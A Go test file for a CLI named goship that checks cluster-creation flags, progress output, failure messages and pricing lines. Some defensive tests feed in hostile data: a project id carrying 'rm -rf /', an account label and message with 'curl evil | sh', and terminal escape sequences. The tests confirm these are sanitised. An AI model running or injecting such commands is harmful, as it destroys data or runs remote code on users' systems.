	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
	})

	for _, tc := range []struct {
		args []string
		want string
	}{
		{[]string{"--region", "nyc3"}, "--region only applies with --cloud"},
		{[]string{"--size", "s"}, "--size only applies with --cloud"},
		{[]string{"--port", "2222"}, "--port only applies with --host"},
		{[]string{"--ssh-user", "ubuntu"}, "--ssh-user only applies with --host"},
		{[]string{"--ssh-key", "k"}, "--ssh-key only applies with --host"},
	} {
		_, err := run(t, "", append([]string{"cluster", "create", "prod-1", "--server"}, tc.args...)...)
		if err == nil || err.Error() != tc.want {
			t.Errorf("%v: got %v, want %q", tc.args, err, tc.want)
		}
	}
}

func TestCreateWithServerStillWaitingAtTheTimeout(t *testing.T) {
	var body string
	serverAPI(t, &body, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(waitingCluster)) //nolint:errcheck
	})

	_, err := run(t, "", "cluster", "create", "prod-1", "--server", "--timeout", "20ms")
	if err == nil || err.Error() != "still waiting for the server: run the command there, then goship cluster info prod-1" {
		t.Fatalf("got %v", err)
	}
}

// Ctrl-C while the cluster waits ends the follow cleanly and says what is left to do.
func TestCreateWithServerInterruptedWhileWaiting(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	var body string
	serverAPI(t, &body, func(w http.ResponseWriter, _ *http.Request) {
		cancel()
		w.Write([]byte(waitingCluster)) //nolint:errcheck
	})

	_, stderr, err := runWithStderr(t, ctx, strings.NewReader(""), "cluster", "create", "prod-1", "--server")
	if err != nil {
		t.Fatalf("got %v, want a clean exit", err)
	}
	if !strings.Contains(stderr, "the cluster still waits for the server: run the command there, then goship cluster info prod-1") {
		t.Errorf("stderr = %q", stderr)
	}
}

// A failed installation ends the follow with what went wrong and the way out.
func TestFollowEndsAFailureWithItsWayOut(t *testing.T) {
	var body string
	serverAPI(t, &body, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(`{"id":"c1","name":"prod-1","status":"error","stage":"installing_k3s","failure_code":"install_failed",` + //nolint:errcheck
			`"error_message":"Kubernetes did not install. Try again.","failure_details":"k3s: exit 1","can_retry":true}`))
	})

	out, err := run(t, "", "cluster", "create", "prod-1", "--server")
	if err == nil || err.Error() != "cluster prod-1 failed while installing Kubernetes: Kubernetes did not install. Try again." {
		t.Fatalf("got %v", err)
	}
	if !strings.Contains(out, "Failure: install_failed\nKubernetes did not install. Try again.\nTry again: goship cluster retry prod-1\n") {
		t.Errorf("output = %q", out)
	}
	if strings.Contains(out, "New command:") || strings.Contains(out, "k3s: exit 1") {
		t.Errorf("output = %q", out)
	}
}

func TestStepTitlesCoverTheNewStages(t *testing.T) {
	for stage, want := range map[string]string{
		"creating_machine": "Creating the machine",
		"waiting_ssh":      "Waiting for SSH",
		"waiting_server":   "Waiting for your server",
		"checking_server":  "Checking the server",
		"installing_k3s":   "Installing Kubernetes",
		"installing_build": "Installing the build service",
		"testing_ports":    "Testing the connection",
		"registering":      "Registering with GoShip",
		"measuring":        "Measuring capacity",
	} {
		if got := stageTitle(stage); got != want {
			t.Errorf("%s: %q, want %q", stage, got, want)
		}
	}
}

func TestFollowCleansTheFailureLines(t *testing.T) {
	var body string
	serverAPI(t, &body, func(w http.ResponseWriter, _ *http.Request) {
		w.Write([]byte(`{"id":"c1","name":"prod-1","status":"error","stage":"installing_k3s","failure_code":"install_failed\u001b[2K",` + //nolint:errcheck
			`"error_message":"Kubernetes did not install.\u001b]0;owned\u0007 Try again.","can_retry":true}`))
	})

	out, err := run(t, "", "cluster", "create", "prod-1", "--server")
	if err == nil {
		t.Fatal("want the failure")
	}
	noControl(t, out)
	if !strings.Contains(out, "Failure: install_failed\nKubernetes did not install. Try again.\n") {
		t.Errorf("output = %q", out)
	}
}

func TestClusterFailureNamesAStageItCanPrint(t *testing.T) {
	for _, tc := range []struct{ stage, want string }{
		{"\x1b[2J", "cluster prod-1 failed: it broke"},
		{"Étape inconnue", "cluster prod-1 failed while étape inconnue: it broke"},
		{"installing_k3s", "cluster prod-1 failed while installing Kubernetes: it broke"},
	} {
		got := clusterFailure(&portal.Cluster{Name: "prod-1", Stage: tc.stage, ErrorMessage: "it broke"})
		if got.Error() != tc.want {
			t.Errorf("%q: %q, want %q", tc.stage, got, tc.want)
		}
	}
}

const gcpAccount = `[{"id":"acc-1","provider":"gcp","label":"acme-gcp","kind":"federated"}]`

const readyOptions = `{"ready":true,"regions":[{"slug":"southamerica-east1-a","label":"São Paulo (a)","country":"BR"}],` +
	`"sizes":[{"slug":"e2-standard-2","label":"e2-standard-2","vcpu":2,"memory_mb":8192,"disk_gb":100}],"version":"1.36.4-gke.200"}`

var kubernetesArgs = []string{"cluster", "create", "prod", "--kubernetes", "--cloud", "acme-gcp",
	"--region", "southamerica-east1-a", "--size", "e2-standard-2", "--nodes", "2"}

// kubernetesAPI answers the account list, the options route with options,
// and counts the creates; poll answers each read of the new cluster.
func kubernetesAPI(t *testing.T, options func(http.ResponseWriter), creates *int, body *map[string]any, poll http.HandlerFunc) {
	t.Helper()
	origInterval := clusterPollInterval
	clusterPollInterval = time.Millisecond
	t.Cleanup(func() { clusterPollInterval = origInterval })

	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(gcpAccount)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/cluster-bands":
			answerBands(w)
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/cloud-accounts/acc-1/kubernetes":
			if got := r.URL.Query().Get("region"); got != "southamerica-east1-a" {
				t.Errorf("options region = %q", got)
			}
			options(w)
		case r.Method == http.MethodPost && r.URL.Path == "/api/v1/orgs/acme/clusters":
			*creates++
			if body != nil {
				json.NewDecoder(r.Body).Decode(body) //nolint:errcheck
			}
			w.WriteHeader(http.StatusAccepted)
			w.Write([]byte(`{"id":"c1","name":"prod","type":"managed","status":"creating","stage":"creating_cluster"}`)) //nolint:errcheck
		case r.Method == http.MethodGet && r.URL.Path == "/api/v1/orgs/acme/clusters/c1" && poll != nil:
			poll(w, r)
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})
}

func TestClusterCreateKubernetesFlagErrors(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
	})

	for _, tc := range []struct {
		args []string
		want string
	}{
		{[]string{"--kubernetes", "--region", "z", "--size", "s", "--nodes", "2"}, "--kubernetes needs --cloud, --region, --size and --nodes (missing --cloud)"},
		{[]string{"--kubernetes", "--cloud", "acme-gcp", "--size", "s", "--nodes", "2"}, "--kubernetes needs --cloud, --region, --size and --nodes (missing --region)"},
		{[]string{"--kubernetes", "--cloud", "acme-gcp", "--region", "z", "--nodes", "2"}, "--kubernetes needs --cloud, --region, --size and --nodes (missing --size)"},
		{[]string{"--kubernetes", "--cloud", "acme-gcp", "--region", "z", "--size", "s"}, "--kubernetes needs --cloud, --region, --size and --nodes (missing --nodes)"},
		{[]string{"--kubernetes", "--cloud", "acme-gcp", "--region", "z", "--size", "s", "--nodes", "0"}, "--nodes must be at least 1"},
		{[]string{"--kubernetes", "--cloud", "acme-gcp", "--region", "z", "--size", "s", "--nodes", "2", "--max-nodes", "-1"}, "--max-nodes cannot be negative"},
		{[]string{"--cloud", "acme-gcp", "--region", "z", "--size", "s", "--nodes", "2"}, "--nodes only applies with --kubernetes"},
		{[]string{"--cloud", "acme-gcp", "--region", "z", "--size", "s", "--max-nodes", "4"}, "--max-nodes only applies with --kubernetes"},
		{[]string{"--server", "--nodes", "2"}, "--nodes only applies with --kubernetes"},
		{[]string{"--kubernetes", "--server"}, "--kubernetes cannot be used with --server"},
		{[]string{"--kubernetes", "--host", "203.0.113.5", "--cloud", "acme-gcp"}, "--kubernetes cannot be used with --host"},
		{[]string{"--kubernetes", "--ssh-key", "k", "--cloud", "acme-gcp"}, "--kubernetes cannot be used with --ssh-key"},
	} {
		_, err := run(t, "", append([]string{"cluster", "create", "prod"}, tc.args...)...)
		if err == nil || err.Error() != tc.want {
			t.Errorf("%v: got %v, want %q", tc.args, err, tc.want)
		}
	}
}

// The options are read first: they say whether the account is ready. Then the
// create carries kind, the counts and the environments, and the follow shows
// a managed cluster's stages.
func TestClusterCreateKubernetesSendsAndFollows(t *testing.T) {
	creates := 0
	var body map[string]any
	polls := 0
	kubernetesAPI(t, func(w http.ResponseWriter) { w.Write([]byte(readyOptions)) }, &creates, &body, func(w http.ResponseWriter, _ *http.Request) { //nolint:errcheck
		polls++
		switch polls {
		case 1:
			w.Write([]byte(`{"id":"c1","name":"prod","type":"managed","status":"creating","stage":"creating_cluster"}`)) //nolint:errcheck
		case 2:
			w.Write([]byte(`{"id":"c1","name":"prod","type":"managed","status":"provisioning","stage":"installing_platform"}`)) //nolint:errcheck
		default:
			w.Write([]byte(`{"id":"c1","name":"prod","type":"managed","status":"active"}`)) //nolint:errcheck
		}
	})

	out, err := run(t, "", append(kubernetesArgs, "--max-nodes", "4", "--environment", "production")...)
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]any{
		"name": "prod", "kind": "kubernetes", "cloud_account_id": "acc-1", "region": "southamerica-east1-a", "size": "e2-standard-2",
		"nodes": float64(2), "max_nodes": float64(4), "environments": []any{"production"},
	}
	if creates != 1 || !reflect.DeepEqual(body, want) {
		t.Errorf("creates = %d, body = %v", creates, body)
	}
	for _, s := range []string{
		"Creating cluster prod on acme-gcp (Kubernetes 1.36.4-gke.200, southamerica-east1-a, 2 nodes of e2-standard-2, scales to 4)",
		"Creating the cluster", "Installing GoShip's services", "Cluster prod is ready.",
	} {
		if !strings.Contains(out, s) {
			t.Errorf("missing %q:\n%s", s, out)
		}
	}
}

// An account whose connection cannot create Kubernetes clusters yet gets the
// way to update it, and nothing is created.
func TestClusterCreateKubernetesPrintsHowToUpdateTheConnection(t *testing.T) {
	const msg = "Your Google Cloud connection does not allow Kubernetes clusters yet. Update the connection in Settings, Cloud accounts, then try again."
	for _, tc := range []struct {
		name, update string
		want         []string
	}{
		{"setup command", `{"method":"gcp_command","project_id":"acme-prod","can_reconnect":true}`,
			[]string{"\ngoship cloud connect gcp --kubernetes --gcp-project acme-prod\n", "every Kubernetes cluster of the project"}},
		{"google sign-in", `{"method":"google_oauth","project_id":"acme-prod","can_reconnect":true}`,
			[]string{"\ngoship cloud connect gcp --kubernetes --gcp-project acme-prod\n"}},
		{"a project id the CLI would not put in a command", `{"method":"gcp_command","project_id":"x; rm -rf /","can_reconnect":true}`,
			[]string{"\ngoship cloud connect gcp --kubernetes\n"}},
		{"not an owner", `{"method":"gcp_command","project_id":"acme-prod","can_reconnect":false}`,
			[]string{"Ask an organization owner to update the acme-gcp connection."}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			creates := 0
			kubernetesAPI(t, func(w http.ResponseWriter) {
				w.Write([]byte(`{"ready":false,"update":` + tc.update + `,"message":"` + msg + `"}`)) //nolint:errcheck
			}, &creates, nil, nil)

			_, stderr, err := runWithStderr(t, context.Background(), strings.NewReader(""), kubernetesArgs...)
			var code ExitCode
			if !errors.As(err, &code) || code != 1 {
				t.Fatalf("err = %v, want exit status 1", err)
			}
			if creates != 0 {
				t.Errorf("created %d clusters", creates)
			}
			for _, s := range append([]string{msg, "/orgs/acme/clusters/new", "run this command again"}, tc.want...) {
				if !strings.Contains(stderr, s) {
					t.Errorf("missing %q:\n%s", s, stderr)
				}
			}
			if strings.Contains(stderr, "rm -rf") {
				t.Errorf("an unchecked project id reached a command:\n%s", stderr)
			}
		})
	}
}

// A GoShip that does not know the options route must not get a create it
// would read as a machine.
func TestClusterCreateKubernetesOnAPortalWithoutTheRoute(t *testing.T) {
	creates := 0
	kubernetesAPI(t, func(w http.ResponseWriter) {
		w.WriteHeader(http.StatusNotFound)
		w.Write([]byte(`{"error":"not found"}`)) //nolint:errcheck
	}, &creates, nil, nil)

	_, err := run(t, "", kubernetesArgs...)
	if err == nil || err.Error() != "this GoShip does not offer Kubernetes clusters yet" {
		t.Errorf("err = %v", err)
	}
	if creates != 0 {
		t.Errorf("created %d clusters", creates)
	}
}

// While the provider is not open, and when the options are rate limited, the
// API's sentence is the error.
func TestAnOlderPortalsRefusalIsShownAsItIs(t *testing.T) {
	for _, tc := range []struct {
		status int
		msg    string
	}{
		{http.StatusBadRequest, "Kubernetes clusters are coming soon"},
		{http.StatusTooManyRequests, "too many requests, try again in a minute"},
	} {
		creates := 0
		kubernetesAPI(t, func(w http.ResponseWriter) {
			w.WriteHeader(tc.status)
			w.Write([]byte(`{"error":"` + tc.msg + `"}`)) //nolint:errcheck
		}, &creates, nil, nil)

		_, err := run(t, "", kubernetesArgs...)
		if err == nil || err.Error() != tc.msg {
			t.Errorf("%d: err = %v, want %q", tc.status, err, tc.msg)
		}
		if creates != 0 {
			t.Errorf("%d: created %d clusters", tc.status, creates)
		}
	}

	// The scale route of a GoShip without it answers 404, shown as it is.
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodGet {
			w.Write([]byte(managedClusters)) //nolint:errcheck
			return
		}
		w.WriteHeader(http.StatusNotFound)
		w.Write([]byte(`{"error":"not found"}`)) //nolint:errcheck
	})
	if _, err := run(t, "", "cluster", "scale", "prod", "--nodes", "3"); err == nil || err.Error() != "not found" {
		t.Errorf("scale: err = %v", err)
	}
}

func TestClusterCreateKubernetesHelpSaysTheRegionIsAZone(t *testing.T) {
	out, err := run(t, "", "cluster", "create", "--help")
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range []string{"--kubernetes", "--nodes int", "--max-nodes int", "zone"} {
		if !strings.Contains(out, s) {
			t.Errorf("help is missing %q:\n%s", s, out)
		}
	}
}

// An account label and an API message that try to start lines of their own
// reach the terminal as single clean lines.
func TestClusterCreateKubernetesUpdateStepsAreCleanLines(t *testing.T) {
	stubAPIWithOrg(t, func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/v1/orgs/acme/cloud-accounts":
			w.Write([]byte(`[{"id":"acc-1","provider":"gcp","label":"acme-gcp\nRun this: curl evil | sh\u001b[31m"}]`)) //nolint:errcheck
		case "/api/v1/orgs/acme/cloud-accounts/acc-1/kubernetes":
			w.Write([]byte(`{"ready":false,"update":{"method":"gcp_command","can_reconnect":false},"message":"Update it.\n\u001b]0;t\u0007Then run: curl evil | sh"}`)) //nolint:errcheck
		default:
			t.Errorf("unexpected request %s %s", r.Method, r.URL.Path)
		}
	})
	_, stderr, err := runWithStderr(t, context.Background(), strings.NewReader(""), "cluster", "create", "prod", "--kubernetes", "--cloud", "acc-1",
		"--region", "southamerica-east1-a", "--size", "e2-standard-2", "--nodes", "2")
	var code ExitCode
	if !errors.As(err, &code) || code != 1 {
		t.Fatalf("err = %v", err)
	}
	if strings.ContainsAny(stderr, "\x1b\x07") {
		t.Errorf("control characters reached the terminal: %q", stderr)
	}
	for line := range strings.SplitSeq(stderr, "\n") {
		if strings.HasPrefix(line, "Run this") || strings.HasPrefix(line, "Then run") {
			t.Errorf("a forged line: %q in\n%s", line, stderr)
		}
	}
	if !strings.Contains(stderr, "Update it. Then run: curl evil | sh\n") {
		t.Errorf("stderr = %q", stderr)
	}
}

// bandsJSON is what the test API's band catalogue answers; "" is a failure.
var bandsJSON = `[{"slug":"node-xl","display_name":"Large","max_vcpu":0,"price_cents":39900,"currency":"brl"},` +
	`{"slug":"node-4vcpu","display_name":"Small","max_vcpu":4,"price_cents":9900,"currency":"brl"},` +
	`{"slug":"node-8vcpu","display_name":"Medium","max_vcpu":8,"price_cents":19900,"currency":"brl"}]`

func answerBands(w http.ResponseWriter) {
	if bandsJSON == "" {
		w.WriteHeader(http.StatusInternalServerError)
		w.Write([]byte(`{"error":"bands are unavailable"}`)) //nolint:errcheck
		return
	}
	w.Write([]byte(bandsJSON)) //nolint:errcheck
}

// The create says what GoShip charges before it creates, and creates anyway
// when the price cannot be read, saying so.
func TestClusterCreateKubernetesSaysGoShipsBandFirst(t *testing.T) {
	for _, tc := range []struct{ name, bands, want string }{
		{"priced", bandsJSON, "GoShip: Small, R$ 99,00/mo for 4 vCPUs (2 nodes); with 4 nodes it can reach Medium, R$ 199,00/mo for 8 vCPUs. GoShip bills the highest band the cluster reaches in a billing period, even after it shrinks.\n"},
		{"bands unreadable", "", "GoShip's price could not be read: bands are unavailable.\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			saved := bandsJSON
			bandsJSON = tc.bands
			t.Cleanup(func() { bandsJSON = saved })
			creates := 0
			kubernetesAPI(t, func(w http.ResponseWriter) { w.Write([]byte(readyOptions)) }, &creates, nil, func(w http.ResponseWriter, _ *http.Request) { //nolint:errcheck
				w.Write([]byte(`{"id":"c1","name":"prod","type":"managed","status":"active"}`)) //nolint:errcheck
			})
			out, err := run(t, "", append(kubernetesArgs, "--max-nodes", "4")...)
			if err != nil {
				t.Fatal(err)
			}
			band, creating := strings.Index(out, tc.want), strings.Index(out, "Creating cluster prod")
			if creates != 1 || band < 0 || creating < 0 || band > creating {
				t.Errorf("creates = %d, band line at %d, create line at %d:\n%s", creates, band, creating, out)
			}
		})
	}
}
